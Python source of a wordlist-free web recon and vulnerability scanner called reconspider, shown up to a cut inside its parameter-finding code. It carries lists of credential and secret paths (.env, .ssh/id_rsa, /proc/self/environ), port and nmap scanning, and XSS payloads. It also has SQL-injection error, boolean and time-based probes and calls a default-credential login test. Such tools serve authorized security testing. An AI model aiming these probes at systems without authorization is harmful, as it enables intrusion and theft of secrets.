#!/usr/bin/env python3
"""
reconspider — wordlist-free web recon and vulnerability scanner.

Crawls the target to learn its own structure, then fuzzes based on what it
finds. Extracts links from HTML/JS/CSS, parses robots.txt and sitemap.xml,
fingerprints the tech stack to generate framework-specific paths, and mutates
every discovered path with common extensions and traversal patterns.

No wordlists. No hardcoded paths. It builds its own from the target.

DISCLAIMER: Use on systems you own or are authorized to test. This tool
requests real paths on a live server — it is noisy by nature.
"""

import argparse
import ipaddress
import json
import re
import shutil
import socket
import sys
import time
import urllib.parse
from collections import deque
from concurrent.futures import ThreadPoolExecutor, as_completed
from threading import Lock

try:
    import requests
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except ImportError:
    sys.exit("[-] Missing dependency: pip install requests")

PROG = "reconspider"
VERSION = "0.8.0"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0"

# ----------------------------------------------------------- tech stacks

TECH_PATHS = {
    "wordpress": [
        "/wp-admin/", "/wp-login.php", "/wp-content/uploads/",
        "/wp-content/plugins/", "/wp-includes/", "/xmlrpc.php",
        "/wp-json/wp/v2/users", "/wp-json/wp/v2/posts",
        "/wp-cron.php", "/readme.html", "/license.txt",
    ],
    "laravel": [
        "/.env", "/storage/logs/laravel.log", "/telescope",
        "/horizon", "/.git/config", "/config/app.php",
    ],
    "drupal": [
        "/core/", "/modules/", "/sites/default/settings.php",
        "/CHANGELOG.txt", "/user/login", "/admin/content",
    ],
    "joomla": [
        "/administrator/", "/configuration.php~", "/components/",
        "/modules/", "/templates/", "/language/",
    ],
    "django": [
        "/admin/", "/static/admin/", "/__debug__/",
        "/api/", "/swagger/", "/redoc/",
    ],
    "nextjs": [
        "/_next/data/", "/_next/static/", "/api/health",
        "/.next/", "/next.config.js",
    ],
    "spring": [
        "/actuator", "/actuator/env", "/actuator/health",
        "/swagger-ui.html", "/v2/api-docs", "/jolokia/",
    ],
    "nginx_default": [
        "/server-status", "/server-info",
    ],
    "apache_default": [
        "/server-status", "/server-info", ".htaccess",
        "/.htpasswd",
    ],
}

TECH_SIGNS = {
    "wordpress": [r"wp-content", r"wp-includes", r"wordpress", r"wp-json"],
    "laravel": [r"laravel", r"csrf-token", r"XSRF-TOKEN"],
    "drupal": [r"drupal", r"Drupal\.settings", r"sites/default"],
    "joomla": [r"joomla", r"/administrator/", r"com_content"],
    "django": [r"csrfmiddlewaretoken", r"django", r"admin/"],
    "nextjs": [r"_next", r"__NEXT_DATA__", r"next"],
    "spring": [r"spring", r"Whitelabel Error", r"actuator"],
}

EXTENSIONS = ["", ".bak", ".old", ".php", ".html", ".txt", ".json",
              ".xml", ".zip", ".tar.gz", ".sql", ".log", ".conf",
              ".swp", "~", ".orig"]

# ----------------------------------------- open server / admin panels

OPEN_PORTS = {
    21: "FTP", 22: "SSH", 25: "SMTP", 53: "DNS",
    80: "HTTP", 443: "HTTPS", 110: "POP3", 143: "IMAP",
    445: "SMB", 993: "IMAPS", 995: "POP3S", 1433: "MSSQL",
    1521: "Oracle", 3306: "MySQL", 3389: "RDP", 5432: "PostgreSQL",
    6379: "Redis", 27017: "MongoDB", 9200: "Elasticsearch",
    11211: "Memcached", 8080: "HTTP-Alt", 8443: "HTTPS-Alt",
    9090: "HTTP-Alt", 6443: "Kubernetes-API", 2375: "Docker",
    2376: "Docker-TLS", 5601: "Kibana", 3000: "Grafana/Node",
    8001: "HTTP-Alt", 8888: "HTTP-Alt", 9443: "HTTPS-Alt",
    2181: "ZooKeeper", 9092: "Kafka", 15672: "RabbitMQ-UI",
}

TOP_PORTS = [21, 22, 25, 53, 80, 110, 135, 139, 143, 443, 445, 993, 995,
             1433, 1521, 3306, 3389, 5432, 5900, 6379, 8080, 8443, 8888,
             9090, 9200, 27017]

BANNER_PATTERNS = {
    "SSH": r"SSH|OpenSSH|ssh",
    "FTP": r"FTP|vsftpd|ProFTPD|FileZilla",
    "SMTP": r"SMTP|Postfix|Exim|Sendmail|ESMTP",
    "HTTP": r"HTTP|Apache|nginx|IIS|lighttpd",
    "MySQL": r"MySQL|MariaDB",
    "PostgreSQL": r"PostgreSQL|PSQL",
    "Redis": r"Redis",
    "MongoDB": r"MongoDB",
}

ADMIN_PANELS = [
    "/phpmyadmin/", "/adminer.php", "/adminer/",
    "/grafana/", "/kibana/", "/app/kibana/",
    "/kibana/app/discover", "/prometheus/",
    "/jenkins/", "/jenkins/login",
    "/sonarqube/", "/dashboard/",
    "/cockpit/", "/portainer/",
    "/admin/", "/administrator/", "/manager/html",
    "/solr/", "/admin/console",
    "/.kibana/", "/_plugin/head/",
    "/api/health", "/api/status", "/api/v1/info",
    "/graphql", "/swagger-ui.html", "/swagger/",
    "/docs/", "/redoc/",
]

# --------------------------------------------------------- sensitive files

SENSITIVE_FILES = {
    "env": [
        "/.env", "/.env.local", "/.env.production", "/.env.staging",
        "/.env.development", "/.env.backup", "/.env.old", "/env.php",
        "/env.bak", "/.env.sample",
    ],
    "git": [
        "/.git/config", "/.git/HEAD", "/.gitignore", "/.gitattributes",
    ],
    "config": [
        "/config.php", "/config.php.bak", "/config.php~", "/config.php.old",
        "/config.yml", "/config.json", "/config.xml", "/config.ini",
        "/settings.py", "/database.yml", "/database.yml.bak",
        "/application.yml", "/application.properties",
        "/wp-config.php", "/wp-config.php.bak", "/wp-config.php~",
        "/wp-config.php.old", "/wp-config.php.dist",
        "/configuration.php", "/configuration.php.bak",
        "/settings.php", "/settings.php.bak",
    ],
    "backup": [
        "/backup/", "/backups/", "/dump.sql", "/dump.sql.gz",
        "/database.sql", "/database.sql.gz", "/db.sql", "/db.sql.gz",
        "/backup.sql", "/backup.tar.gz", "/backup.zip",
        "/site.tar.gz", "/site.zip", "/www.zip", "/www.tar.gz",
        "/wwwroot.zip", "/public_html.zip",
    ],
    "ssh": [
        "/.ssh/", "/.ssh/id_rsa", "/.ssh/authorized_keys",
        "/.ssh/id_rsa.pub", "/.ssh/config",
    ],
    "debug": [
        "/phpinfo.php", "/info.php", "/test.php", "/debug/", "/trace/",
        "/server-status", "/server-info", "/_profiler/", "/_profiler/phpinfo",
        "/elmah.axd", "/trace.axd",
    ],
    "logs": [
        "/access.log", "/error.log", "/debug.log", "/app.log",
        "/application.log", "/system.log", "/nginx/access.log",
        "/apache2/access.log", "/logs/access.log", "/logs/error.log",
        "/var/log/", "/proc/self/environ",
    ],
    "source": [
        "/.git/HEAD", "/README.md", "/README", "/CHANGELOG.md",
        "/package.json", "/composer.json", "/Gemfile", "/requirements.txt",
        "/Dockerfile", "/docker-compose.yml", "/docker-compose.yaml",
        "/Makefile", "/Vagrantfile", "/.travis.yml", "/.github/",
        "/.gitlab-ci.yml",
    ],
    "sensitive_dirs": [
        "/admin/", "/administrator/", "/phpmyadmin/", "/adminer.php",
        "/manager/", "/console/", "/debug/", "/test/", "/staging/",
        "/dev/", "/_dev/", "/beta/", "/tmp/", "/temp/",
    ],
}

# ----------------------------------------------------------- discovery

def extract_links(html, base_url):
    """Pull internal paths from HTML attributes and inline content."""
    parsed = urllib.parse.urlparse(base_url)
    base_domain = parsed.netloc
    paths = set()

    # href, src, action, data-* attributes
    for m in re.finditer(r'(?:href|src|action|data-[a-z]+)=["\']([^"\'#]+)', html):
        url = m.group(1)
        u = urllib.parse.urlparse(url)
        if u.netloc and u.netloc != base_domain:
            continue
        path = u.path or "/"
        paths.add(path)

    # inline JS: fetch(), XMLHttpRequest, route strings
    for m in re.finditer(r'''(?:fetch|get|post|put|delete|patch)\s*\(\s*['"`]([^'"`\s]+)''', html, re.I):
        p = urllib.parse.urlparse(m.group(1))
        if p.path:
            paths.add(p.path)

    # API-style paths in quotes (query strings stripped via urlparse)
    for m in re.finditer(r'''['"`]([^'"`\s]+)['"`]''', html):
        p = urllib.parse.urlparse(m.group(1))
        if p.path and re.match(r'^/(?:api|v\d|graphql|rest)/', p.path):
            paths.add(p.path)

    return paths


def extract_js_routes(js_text):
    """Extract route definitions from JavaScript source."""
    paths = set()
    # Express/Koa route definitions: app.get('/path', ...)
    for m in re.finditer(r'''(?:app|router)\.(?:get|post|put|delete|patch|use)\s*\(\s*['"`]([^'"`]+)''', js_text):
        paths.add(m.group(1))
    # React Router: path: '/path' or element={<Component />}
    for m in re.finditer(r'''path:\s*['"`]([^'"`]+)''', js_text):
        if m.group(1).startswith("/"):
            paths.add(m.group(1))
    # Vue Router: path: '/path'
    for m in re.finditer(r'''path\s*:\s*['"`]([^'"`]+)''', js_text):
        if m.group(1).startswith("/"):
            paths.add(m.group(1))
    return paths


def parse_robots(base_url):
    """Parse robots.txt for disallowed paths."""
    paths = set()
    try:
        r = requests.get(f"{base_url}/robots.txt", headers={"User-Agent": UA},
                         timeout=8, verify=False, allow_redirects=True)
        if r.status_code == 200:
            for m in re.finditer(r'(?:Disallow|Allow):\s*(\S+)', r.text):
                path = m.group(1)
                if path and path != "/":
                    paths.add(path)
                    # also try the parent directory
                    parts = path.rstrip("/").rsplit("/", 1)
                    if len(parts) > 1:
                        paths.add(parts[0] + "/")
    except Exception:
        pass
    return paths


def parse_sitemap(base_url):
    """Parse sitemap.xml for all URLs."""
    paths = set()
    for suffix in ("/sitemap.xml", "/sitemap_index.xml"):
        try:
            r = requests.get(f"{base_url}{suffix}", headers={"User-Agent": UA},
                             timeout=8, verify=False, allow_redirects=True)
            if r.status_code == 200:
                for m in re.finditer(r'<loc>([^<]+)</loc>', r.text):
                    u = urllib.parse.urlparse(m.group(1))
                    if u.path:
                        paths.add(u.path)
        except Exception:
            continue
    return paths


def fingerprint_tech(response, html=""):
    """Detect the tech stack from headers, HTML, and known signatures."""
    detected = set()
    headers_text = str(response.headers).lower()
    body = (headers_text + " " + html[:50000].lower())

    for tech, patterns in TECH_SIGNS.items():
        for pat in patterns:
            if re.search(pat, body, re.I):
                detected.add(tech)
                break

    server = (response.headers.get("Server") or "").lower()
    if "nginx" in server:
        detected.add("nginx_default")
    elif "apache" in server:
        detected.add("apache_default")

    return detected


def check_path(base_url, path, session, throttle=None, want_title=True,
               on_request=None):
    """Check if a path exists. Returns (path, status, size, title).

    HEAD first (cheap), falls back to GET when HEAD is blocked. For hits
    (200/201/401/403) a follow-up GET grabs the page <title> for triage.
    """
    url = base_url.rstrip("/") + path
    title = ""
    for method in (session.head, session.get):
        try:
            if throttle:
                throttle()
            r = method(url, headers={"User-Agent": UA}, timeout=6,
                       verify=False, allow_redirects=False)
            if on_request:
                on_request()
            if r.status_code not in (200, 201, 301, 302, 307, 308, 401, 403):
                return None
            if want_title and r.status_code in (200, 201, 401, 403):
                if throttle:
                    throttle()
                g = session.get(url, headers={"User-Agent": UA}, timeout=6,
                                verify=False, allow_redirects=True)
                if on_request:
                    on_request()
                m = re.search(r"<title[^>]*>(.*?)</title>", g.text, re.S | re.I)
                title = m.group(1).strip()[:60] if m else ""
            return (path, r.status_code,
                    r.headers.get("Content-Length", "?"), title)
        except Exception:
            continue
    return None


def detect_404(base_url, session):
    """Request a random path to fingerprint the custom 404 page."""
    import hashlib
    nonce = hashlib.md5(str(time.time()).encode()).hexdigest()[:12]
    url = f"{base_url}/__pf_nonexistent_{nonce}__"
    try:
        r = session.get(url, timeout=6, verify=False, allow_redirects=True)
        title_match = re.search(r"<title[^>]*>(.*?)</title>", r.text, re.S | re.I)
        title = title_match.group(1).strip()[:60] if title_match else ""
        return {"status": r.status_code, "size": len(r.content),
                "body_hash": hashlib.md5(r.content).hexdigest(), "title": title}
    except Exception:
        return None


def dork_search(base_url, domain, lightweight=True):
    """Use search engines to find indexed pages on the target.

    lightweight=True (default): Brave only, single page, quick timeout —
    fails silently and adds ~5s. lightweight=False: full Google + Brave sweep.
    """
    paths = set()
    searchers = [
        ("https://search.brave.com/search?q=site:{d}&source=web", [0]),
    ]
    if not lightweight:
        searchers.append(("https://www.google.com/search?q=site:{d}&num=50&start={n}",
                          list(range(0, 150, 50))))
    for url_template, offsets in searchers:
        for start in offsets:
            try:
                url = url_template.format(d=domain, n=start)
                r = requests.get(url, headers={
                    "User-Agent": UA,
                    "Accept-Language": "en-US,en;q=0.9",
                }, timeout=10, verify=False)
                if r.status_code != 200:
                    continue
                for m in re.finditer(rf'https?://{re.escape(domain)}(/[^\s"\'<>?#]+)', r.text):
                    path = urllib.parse.urlparse(m.group(1)).path
                    if path and len(path) > 1 and not path.endswith(('.css', '.js', '.png', '.jpg')):
                        paths.add(path)
                time.sleep(1)
            except Exception:
                continue
    return paths


def scan_open_services(base_url, session, full=False):
    """Scan ports and grab banners for service detection."""
    import socket as _socket
    host = urllib.parse.urlparse(base_url).hostname
    found_services = []
    ports_to_scan = OPEN_PORTS if full else TOP_PORTS

    def check_port(port):
        s = _socket.socket(_socket.AF_INET, _socket.SOCK_STREAM)
        s.settimeout(2)
        try:
            s.connect((host, port))
            banner = ""
            try:
                s.settimeout(1)
                data = s.recv(1024)
                banner = data.decode("utf-8", errors="ignore").strip()
            except Exception:
                pass
            return port, banner
        except Exception:
            return port, None
        finally:
            s.close()

    with ThreadPoolExecutor(max_workers=20) as pool:
        futures = {pool.submit(check_port, p): p for p in ports_to_scan}
        for fut in as_completed(futures):
            port, banner = fut.result()
            if banner is not None:
                svc = OPEN_PORTS.get(port, f"port-{port}")
                version = ""
                for pat_name, pat in BANNER_PATTERNS.items():
                    if re.search(pat, banner, re.I):
                        version = banner[:60]
                        break
                found_services.append({"port": port, "service": svc,
                                       "banner": banner[:100], "version": version})

    scheme = urllib.parse.urlparse(base_url).scheme
    for svc in found_services:
        if "HTTP" in svc["service"] or svc["port"] in (3000, 5601, 8001, 8888, 9443):
            for panel in ADMIN_PANELS:
                try:
                    r = session.get(
                        f"{scheme}://{host}:{svc['port']}{panel}",
                        timeout=5, verify=False, allow_redirects=True,
                    )
                    if r.status_code in (200, 301, 302, 401):
                        svc.setdefault("panels", []).append(panel)
                except Exception:
                    pass

    return found_services


def run_nmap(host, scan_type="quick"):
    """Run nmap and parse XML output. Returns list of service dicts."""
    import subprocess as _subprocess
    import xml.etree.ElementTree as _ET

    if scan_type == "quick":
        cmd = ["nmap", "-sC", "-sV", "-oX", "-", host]
    elif scan_type == "full":
        cmd = ["nmap", "-sC", "-sV", "-p-", "-oX", "-", host]
    elif scan_type == "udp":
        cmd = ["nmap", "-sU", "--min-rate", "10000", "-p-", "-oX", "-", host]
    else:
        return []

    try:
        result = _subprocess.run(cmd, capture_output=True, text=True, timeout=600)
        root = _ET.fromstring(result.stdout)
        services = []
        for host_elem in root.findall(".//host"):
            for port_elem in host_elem.findall(".//port"):
                portid_str = port_elem.get("portid")
                if not portid_str:
                    continue
                portid = int(portid_str)
                state = port_elem.find("state")
                if state is not None and state.get("state") == "open":
                    svc_elem = port_elem.find("service")
                    svc_name = svc_elem.get("name", "unknown") if svc_elem else "unknown"
                    svc_product = svc_elem.get("product", "") if svc_elem else ""
                    svc_version = svc_elem.get("version", "") if svc_elem else ""
                    ver_str = f"{svc_product} {svc_version}".strip()
                    services.append({"port": portid, "service": svc_name,
                                     "version": ver_str, "banner": ""})
        return services
    except Exception:
        return []


def recursive_dir_exploit(found_paths):
    """If a directory is found, generate sub-paths to explore."""
    DIR_SUBS = [
        "config", "backup", "uploads", "admin", "debug", "test",
        "old", "new", "data", "temp", "cache", "logs", "api",
        "users", "accounts", "files", "images", "static",
        "assets", "scripts", "styles", "docs", "help",
        "robots.txt", ".env", ".git/HEAD", "web.config",
        "server-status", "server-info", "package.json",
        "composer.json", "Makefile", "Dockerfile",
    ]
    dirs = set()
    for path, status, _, _ in found_paths:
        if status in (200, 301, 302) and path.endswith("/"):
            for sub in DIR_SUBS:
                dirs.add(path + sub)
                dirs.add(path + sub + "/")
    return dirs


# --------------------------------------------------------------- fuzzer

class Pathfinder:
    def __init__(self, base_url, max_depth=3, threads=10, rate=10, timeout=8,
                 cookie=None, auth=None, host_header=None):
        self.base_url = base_url.rstrip("/")
        self.max_depth = max_depth
        self.threads = threads
        self.rate = rate
        self.timeout = timeout
        self.visited = set()
        self.found = []
        self.found_lock = Lock()
        self.session = requests.Session()
        self.session.verify = False
        self.session.headers.update({"User-Agent": UA})
        if cookie:
            from http.cookies import SimpleCookie
            sc = SimpleCookie()
            sc.load(cookie)
            for k, m in sc.items():
                self.session.cookies.set(k, m.value)
        if auth:
            self.session.auth = tuple(auth.split(":", 1)) if ":" in auth else (auth, "")
        if host_header:
            self.session.headers["Host"] = host_header
        self.delay = 1.0 / rate if rate > 0 else 0
        self.last_request = 0
        self.crawl_count = 0
        self._crawled = set()
        self._dork = False
        self._dork_full = False
        self._scan_ports = False
        self._no_dedup = False
        self._no_title = False
        self._vuln = False
        self._login = False
        self._no_vuln = False
        self._no_login = False
        self._no_nmap = False
        self._no_dork = False
        self._found_login_form = False
        self._custom_xss = []
        self.not_found = None
        self.open_services = []
        self.vulns = []
        self.sensitive = []

    def _throttle(self):
        elapsed = time.time() - self.last_request
        if elapsed < self.delay:
            time.sleep(self.delay - elapsed)
        self.last_request = time.time()

    def _get(self, path):
        self._throttle()
        try:
            r = self.session.get(
                self.base_url + path,
                timeout=self.timeout,
                allow_redirects=True,
            )
            self.crawl_count += 1
            return r
        except Exception:
            return None

    def _check(self, path):
        if path in self.visited:
            return None
        self.visited.add(path)
        self._throttle()
        return check_path(self.base_url, path, self.session,
                          throttle=self._throttle,
                          want_title=not self._no_title,
                          on_request=lambda: self._count())
    def _count(self):
        self.crawl_count += 1

    def discover_from_page(self, path):
        """Crawl a page, extract links and tech info."""
        r = self._get(path)
        if not r:
            return set()
        html = r.text
        if (not self._found_login_form
                and re.search(r'<input\b[^>]*type=["\']password["\']', html, re.I)):
            self._found_login_form = True
        links = extract_links(html, self.base_url + path)
        # also check linked JS files
        js_urls = re.findall(r'src=["\']([^"\']+\.js[^"\']*)', html)
        for js_url in js_urls:
            u = urllib.parse.urlparse(js_url)
            js_path = u.path
            if js_path and js_path not in self.visited:
                self.visited.add(js_path)
                jr = self._get(js_path)
                if jr:
                    links |= extract_js_routes(jr.text)
                    links |= extract_links(jr.text, self.base_url + js_path)
        return links

    def run(self):
        """Main discovery loop."""
        print(f"\n[*] Target: {self.base_url}")
        print(f"[*] Max depth: {self.max_depth}, Threads: {self.threads}, Rate: {self.rate}/s\n")

        # Phase 0: 404 fingerprinting
        print("[*] Phase 0: Fingerprinting custom 404...")
        self.not_found = detect_404(self.base_url, self.session)
        if self.not_found:
            print(f"[+] Custom 404 detected: status={self.not_found['status']} "
                  f"size={self.not_found['size']}b title='{self.not_found['title']}'")
        else:
            print("[+] No custom 404 detected (server returns real errors)")

        # Phase 1: Seed from standard endpoints
        seeds = {"/", "/robots.txt", "/sitemap.xml", "/.env", "/.git/config",
                 "/.git/HEAD", "/favicon.ico", "/crossdomain.xml",
                 "/sitemap_index.xml", "/wp-login.php", "/.htaccess"}

        # Phase 2: Seed from robots.txt + sitemap
        print("[*] Phase 1: Parsing robots.txt and sitemap...")
        seeds |= parse_robots(self.base_url)
        seeds |= parse_sitemap(self.base_url)
        print(f"[+] {len(seeds)} seed paths from standard endpoints")

        # Phase 3: Search engine dorking
        domain = urllib.parse.urlparse(self.base_url).hostname
        if getattr(self, '_dork', False) and domain:
            mode = "full" if getattr(self, '_dork_full', False) else "lightweight"
            print(f"[*] Phase 2a: Search engine dorking ({mode})...")
            dork_paths = dork_search(self.base_url, domain,
                                     lightweight=not getattr(self, '_dork_full', False))
            seeds |= dork_paths
            print(f"[+] {len(dork_paths)} paths from search engines")

        # Phase 4: Check seeds
        print("[*] Phase 2: Checking seed paths...")
        found_seeds = self._check_batch(seeds)
        print(f"[+] {len(found_seeds)} paths found from seeds")

        # Phase 5: Crawl found pages and extract tech
        print("[*] Phase 3: Crawling discovered pages...")
        all_paths = set(seeds)
        tech = set()

        for depth in range(self.max_depth):
            new_paths = set()
            to_crawl = [p[0] if isinstance(p, tuple) else p
                        for p in found_seeds if (p[0] if isinstance(p, tuple) else p) not in self._crawled]
            print(f"    depth {depth + 1}: crawling {len(to_crawl)} pages...")

            with ThreadPoolExecutor(max_workers=self.threads) as pool:
                futures = {pool.submit(self.discover_from_page, p): p for p in to_crawl[:50]}
                for fut in as_completed(futures):
                    try:
                        links = fut.result()
                        new_paths |= links
                    except Exception:
                        pass
                    self._crawled.add(futures[fut])

            for p in list(self._crawled)[:20]:
                r = self._get(p)
                if r:
                    tech |= fingerprint_tech(r, r.text)

            all_paths |= new_paths
            print(f"    found {len(new_paths)} new paths, tech: {', '.join(sorted(tech)) or 'unknown'}")

            if not new_paths:
                break

        # Phase 6: Generate tech-specific paths
        print("[*] Phase 4: Generating framework-specific paths...")
        tech_paths = set()
        for t in tech:
            if t in TECH_PATHS:
                tech_paths |= set(TECH_PATHS[t])
        print(f"[+] {len(tech_paths)} paths from detected tech: {', '.join(sorted(tech)) or 'none'}")

        # Phase 7: Recursive dir mutation
        print("[*] Phase 5: Recursive directory exploration...")
        dir_paths = recursive_dir_exploit(found_seeds)
        print(f"[+] {len(dir_paths)} sub-paths from discovered directories")

        # Phase 8: Mutate all discovered paths
        print("[*] Phase 6: Mutating discovered paths...")
        mutations = set()
        for p in all_paths | {s[0] if isinstance(s, tuple) else s for s in found_seeds}:
            mutations |= mutate(p)
        mutations |= tech_paths
        mutations |= dir_paths
        print(f"[+] {len(mutations)} paths to check after mutation")

        # Phase 9: Check all mutations
        print("[*] Phase 7: Checking mutations...")
        found_mutations = self._check_batch(mutations)
        print(f"[+] {len(found_mutations)} additional paths found")

        # Phase 10: Open service scan (always runs top ports)
        open_services = []
        use_nmap = (not getattr(self, '_no_nmap', False)
                    and shutil.which("nmap") is not None)
        if use_nmap:
            print("[*] Phase 8: Running nmap scans (auto-detected on PATH)...")
            host = urllib.parse.urlparse(self.base_url).hostname
            quick = run_nmap(host, "quick")
            print(f"    quick scan: {len(quick)} open ports")
            if getattr(self, '_scan_ports', False):
                full = run_nmap(host, "full")
                print(f"    full TCP scan: {len(full)} open ports")
                quick = full
            open_services = quick
            for svc in open_services:
                ver = f" {svc.get('version', '')}" if svc.get('version') else ""
                print(f"    {svc['port']}/tcp  {svc['service']}{ver}")
        else:
            print("[*] Phase 8: Scanning for open services...")
            open_services = scan_open_services(self.base_url, self.session,
                                                full=getattr(self, '_scan_ports', False))
            for svc in open_services:
                panels = svc.get("panels", [])
                banner = svc.get("banner", "")
                panel_str = f" panels={panels}" if panels else ""
                banner_str = f" [{banner[:50]}]" if banner else ""
                print(f"    port {svc['port']}: {svc['service']}{banner_str}{panel_str}")
        print(f"[+] {len(open_services)} open services found")

        all_results = sorted(set(found_seeds) | set(found_mutations), key=lambda x: x[0])

        # Phase 11: Custom 404 filtering
        if self.not_found and not getattr(self, '_no_dedup', False):
            before = len(all_results)
            all_results = [r for r in all_results
                           if not (r[1] == self.not_found['status']
                                   and str(r[2]) == str(self.not_found['size']))]
            filtered = before - len(all_results)
            if filtered:
                print(f"[+] Filtered {filtered} SPA catch-all / custom-404 responses")

        # Phase 12: Content-length dedup
        if not getattr(self, '_no_dedup', False):
            size_groups = {}
            for r in all_results:
                size_groups.setdefault(r[2], []).append(r)
            for size, items in list(size_groups.items()):
                if len(items) >= 5 and size != "?":
                    print(f"[!] SPA catch-all: {len(items)} paths return same size ({size}b) — marking as noisy")

        # Phase 11: Sensitive file check
        self.sensitive = []
        print("[*] Phase 9: Checking for exposed sensitive files...")
        self.sensitive = check_sensitive_files(self.base_url, self.session,
                                               self.not_found, self._throttle, self._count)
        if self.sensitive:
            print(f"[+] {len(self.sensitive)} sensitive files found:")
            for path, status, category in sorted(self.sensitive):
                print(f"    [{category}] {path} ({status})")
        else:
            print("[+] No sensitive files detected")

        # Phase 12: Vulnerability detection (auto-runs when a reason exists)
        self.vulns = []
        want_vuln = not getattr(self, '_no_vuln', False)
        want_login = not getattr(self, '_no_login', False)
        force_vuln = getattr(self, '_vuln', False)
        force_login = getattr(self, '_login', False)
        login_seen = getattr(self, '_found_login_form', False)

        targets = []
        if want_vuln:
            targets = find_params(self.base_url, all_results, self.session,
                                  self._throttle, self._count)
            if targets:
                print(f"[*] Phase 10: Auto-vuln scan — {len(targets)} injectable "
                      f"params found (XSS, SQLi, redirect, SSRF)")
            elif force_vuln:
                print("[*] Phase 10: Forced vuln scan (no params auto-detected)")

        if want_vuln and (targets or force_vuln):
            self.vulns = detect_vulns(self.base_url, all_results, self.session,
                                      self._throttle, self._count,
                                      custom_xss=getattr(self, '_custom_xss', []),
                                      targets=targets)
            if self.vulns:
                print(f"[+] {len(self.vulns)} potential vulnerabilities found")
                for v in self.vulns:
                    print(f"    [{v['type']}] {v['url']}?{v['param']}= "
                          f"({v['detail']})")
            else:
                print("[+] No vulnerabilities detected")

        if want_login and (login_seen or force_login):
            print("[*] Phase 10: Testing login forms for default credentials...")
            extra = [p for p, s, _, _ in all_results if s == 200]
            for login in check_login_forms(self.base_url, self.session,
                                           self._throttle, self._count,
                                           extra_pages=extra):
                self.vulns.append({
                    "type": "DEFAULT-CREDS", "url": login["url"],
                    "param": login["user_field"], "method": "POST",
                    "confirmed": True,
                    "detail": f"default credentials: {login['user']}:{login['pass']}"})
            creds = [v for v in self.vulns if v["type"] == "DEFAULT-CREDS"]
            if creds:
                print(f"[+] {len(creds)} default-credential hits found")
            else:
                print("[+] No default credentials matched")

        self.open_services = open_services
        return all_results, sorted(tech)

    def _check_batch(self, paths):
        results = []
        to_check = [p for p in paths if p not in self.visited]
        with ThreadPoolExecutor(max_workers=self.threads) as pool:
            futures = {pool.submit(self._check, p): p for p in to_check}
            for fut in as_completed(futures):
                result = fut.result()
                if result:
                    results.append(result)
                    with self.found_lock:
                        self.found.append(result)
        return results


def mutate(path):
    """Generate mutated versions of a discovered path."""
    mutations = set()
    base = path.rstrip("/")
    parent = base.rsplit("/", 1)[0] + "/" if "/" in base else "/"

    if "." not in base.split("/")[-1]:
        for ext in EXTENSIONS[1:]:
            mutations.add(base + ext)
    else:
        for ext in EXTENSIONS[1:]:
            mutations.add(base.rsplit(".", 1)[0] + ext)

    mutations.add(parent)

    name = base.split("/")[-1].split(".")[0] if base.split("/")[-1] else ""
    if name:
        for ext in [".bak", ".old", ".sql", ".zip", ".log", ".txt",
                    ".orig", ".swp", "~", ".php", ".conf"]:
            mutations.add(parent + name + ext)

    return mutations


# ---------------------------------------------------------------- vuln scan

import hashlib as _hashlib

XSS_PAYLOADS = [
    ("tag", "<script>alert(1)</script>"),
    ("tag", "<svg onload=alert(1)>"),
    ("tag", "<img src=x onerror=alert(1)>"),
    ("attr", '"><svg/onload=alert(1)>'),
    ("attr", "'><img src=x onerror=alert(1)>"),
    ("script", "</script><script>alert(1)</script>"),
    ("script", "]]></script><script>alert(1)</script>"),
    ("attr", '"><img src=x onerror=alert(1) x="'),
    ("attr", '";alert(1);//'),
    ("event", 'x" autofocus onfocus=alert(1) y="'),
]

SQLI_ERROR_PATTERNS = {
    "MySQL": [
        r"SQL syntax.*?MySQL",
        r"check the manual that (corresponds to|fits) your MySQL server version",
        r"Warning.*?\Wmysqli?_",
        r"MySQLSyntaxErrorException",
        r"Unknown column '[^']+' in 'field list'",
        r"valid MySQL result",
    ],
    "MariaDB": [r"check the manual that (corresponds to|fits) your MariaDB server version"],
    "PostgreSQL": [
        r"PostgreSQL.*?ERROR",
        r"ERROR:\s+syntax error at or near",
        r"Warning.*?\Wpg_",
        r"PSQLException",
        r"PG::SyntaxError",
    ],
    "Microsoft SQL Server": [
        r"Unclosed quotation mark after the character string",
        r"\[SQL Server\]",
        r"ODBC SQL Server Driver",
        r"System\.Data\.SqlClient",
    ],
    "Oracle": [
        r"\bORA-\d{5}",
        r"quoted string not properly terminated",
        r"Oracle error",
        r"SQL command not properly ended",
    ],
    "SQLite": [
        r"SQLiteException",
        r"\[SQLITE_ERROR\]",
        r"sqlite3\.OperationalError",
        r"SQLite error \d+",
        r"Warning.*?\Wsqlite_",
    ],
    "Access": [
        r"Microsoft Access \d+ Driver",
        r"JET Database Engine",
        r"Syntax error \(missing operator\) in query expression",
    ],
    "DB2": [r"DB2 SQL error", r"SQLCODE[=:\d, -]+SQLSTATE", r"\bdb2_\w+\("],
    "Generic": [
        r"You have an error in your SQL syntax",
        r"Unclosed quotation mark",
        r"SQL(?:State|Exception|Server)",
        r"\[Microsoft\]\[ODBC",
        r"SQL syntax error",
    ],
}

SQLI_ERROR_PROBES = ["'", '"', "')", "1' -- -", "' OR '1'='1' -- -", "1 AND 1=1"]

SQLI_BOOLEAN_PAIRS = [
    ("1 AND 1=1", "1 AND 1=2"),
    ("1' AND '1'='1", "1' AND '1'='2"),
]

SQLI_TIME_PAYLOADS = [
    "1 AND SLEEP(3)",
    "1' AND SLEEP(3)-- -",
    "1 AND BENCHMARK(3000000,MD5(1))",
    "1;SELECT SLEEP(3)",
]

SQLI_SKIP_TYPES = ("submit", "button", "image", "reset", "file", "password")


def inject_param(url, param, value):
    """Return a copy of URL with the given query param replaced by value."""
    u = urllib.parse.urlparse(url)
    q = dict(urllib.parse.parse_qsl(u.query, keep_blank_values=True))
    q[param] = value
    return urllib.parse.urlunparse(u._replace(query=urllib.parse.urlencode(q)))


def find_params(base_url, results, session, throttle=None, on_request=None):
    """Collect injectable (url, param, method) from query links and forms.

    Returns a list of dicts: {url, param, method, value, static} where
    static holds extra form fields (e.g. CSRF tokens) to replay on POST.
    """
    targets = {}
    seen = set()

    def add(url, param, method, value, static=None):
        key = (url, param, method)
        if key not in seen:
            seen.add(key)
            targets[key] = [value, static or {}]
        elif static:
            targets[key][1].update(static)

    paths = {"/"}
    for path, status, _, _ in results:
        if status == 200:
            paths.add(path)

    for path in sorted(paths):
        full = base_url + path
        try:
            if throttle:
                throttle()
